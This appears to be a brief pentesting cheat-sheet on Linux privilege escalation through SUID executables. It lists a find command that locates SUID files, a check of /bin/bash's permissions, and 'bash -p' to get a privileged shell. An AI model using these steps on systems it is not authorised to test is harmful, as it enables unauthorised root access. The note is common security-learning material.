# Exploiting SUID Executables(bash, binary)
### Search for SUID files and exploit
`find / -perm /4000 2>/dev/null`
`ls -l /bin/bash` `/bin/bash -p`